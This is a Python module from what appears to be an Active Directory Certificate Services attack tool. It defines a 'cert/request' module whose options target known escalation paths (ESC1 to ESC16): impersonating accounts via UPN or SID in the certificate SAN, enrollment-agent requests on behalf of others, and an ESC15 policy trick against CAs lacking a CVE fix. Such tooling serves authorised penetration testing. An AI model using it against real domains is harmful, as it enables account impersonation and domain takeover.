from __future__ import annotations

from ce2t.application.cert.request import CertRequestService
from ce2t.application.contract import ModuleResult, ModuleRunContext
from ce2t.models import Finding, ReferenceRole
from ce2t.models.constants import APPLICATION_POLICY_NAMES, CLIENT_AUTH_OID
from ce2t.modules.base import BaseModule, ModuleOption


class CertRequestModule(BaseModule):
    name = "cert/request"
    description = "Request a certificate from an enterprise CA"
    preset_esc_ids = frozenset({"ESC1", "ESC2", "ESC9", "ESC13", "ESC15"})
    options = (
        ModuleOption(
            name="FINDING_ID",
            description=(
                "ID of a stored ESC1, ESC2, ESC9, ESC13 or ESC15 finding. Fills CA and TEMPLATE "
                "from it, and for ESC15 also APPLICATION_POLICIES."
            ),
        ),
        ModuleOption(
            name="CA",
            required=True,
            description="Common name of the CA.",
        ),
        ModuleOption(
            name="TEMPLATE",
            required=True,
            description="Template name (cn), not its display name.",
        ),
        ModuleOption(
            name="SUBJECT",
            description="Subject common name. Defaults to the connected account.",
        ),
        ModuleOption(
            name="UPN",
            description=(
                "UPN of the account to impersonate, placed in the subject alternative name (ESC1, "
                "ESC6)."
            ),
        ),
        ModuleOption(
            name="SID",
            description=(
                "SID of the account to impersonate, added as a SAN URI. Gives a strong mapping "
                "when the certificate has no SID extension (ESC9, ESC16)."
            ),
        ),
        ModuleOption(
            name="SAN",
            default="both",
            description="Where UPN and SID are placed: csr (ESC1), attribute (ESC6) or both.",
        ),
        ModuleOption(
            name="ON_BEHALF_OF",
            description=(
                "Account to request for as an enrollment agent, as DOMAIN\\user. Requires AGENT_PFX"
                " (ESC3, ESC15)."
            ),
        ),
        ModuleOption(
            name="AGENT_PFX",
            artifact="PFX",
            description=(
                "Enrollment agent PFX that signs the ON_BEHALF_OF request, as a loot ID or a "
                "file path."
            ),
        ),
        ModuleOption(
            name="AGENT_PFX_PASSWORD",
            sensitive=True,
            description="Password of AGENT_PFX. Entered at a hidden prompt.",
        ),
        ModuleOption(
            name="APPLICATION_POLICIES",
            description=(
                "Application policies to request, as comma-separated names or OIDs (ESC15). Only a"
                " CA without the CVE-2024-49019 fix honours them."
            ),
        ),
        ModuleOption(
            name="PROTOCOL",
            default="icpr",
            description=(
                "Enrollment protocol: icpr (RPC over SMB, port 445) or wcce (DCOM, port 135 and a "
                "dynamic port)."
            ),
        ),
        ModuleOption(
            name="OUTPUT",
            description=(
                "File to write the issued PFX to. Defaults to a file named after the account "
                "in the workspace folder."
            ),
        ),
        ModuleOption(
            name="ENCRYPT_PFX",
            default="false",
            description=(
                "true: encrypt the PFX and ask for its password at run. false: write it "
                "unencrypted."
            ),
        ),
    )

    def __init__(self, service: CertRequestService | None = None) -> None:
        self._service = service or CertRequestService()

    def bind_finding(self, finding: Finding) -> dict[str, str]:
        """CA and template come from the finding; the UPN to impersonate stays the operator's."""
        values = {}
        if finding.esc_id == "ESC15":
            # Without a policy the request is an ordinary enrollment. This one is the
            # impersonation variant; set Certificate Request Agent for the other.
            values["APPLICATION_POLICIES"] = APPLICATION_POLICY_NAMES[CLIENT_AUTH_OID]
        template = finding.reference(ReferenceRole.TEMPLATE)
        authority = finding.reference(ReferenceRole.ISSUING_CA)
        if template is not None:
            values["TEMPLATE"] = template.name
        if authority is not None:
            values["CA"] = authority.name
        return values

    def run(self, context: ModuleRunContext) -> ModuleResult:
        return self._service.run(context)
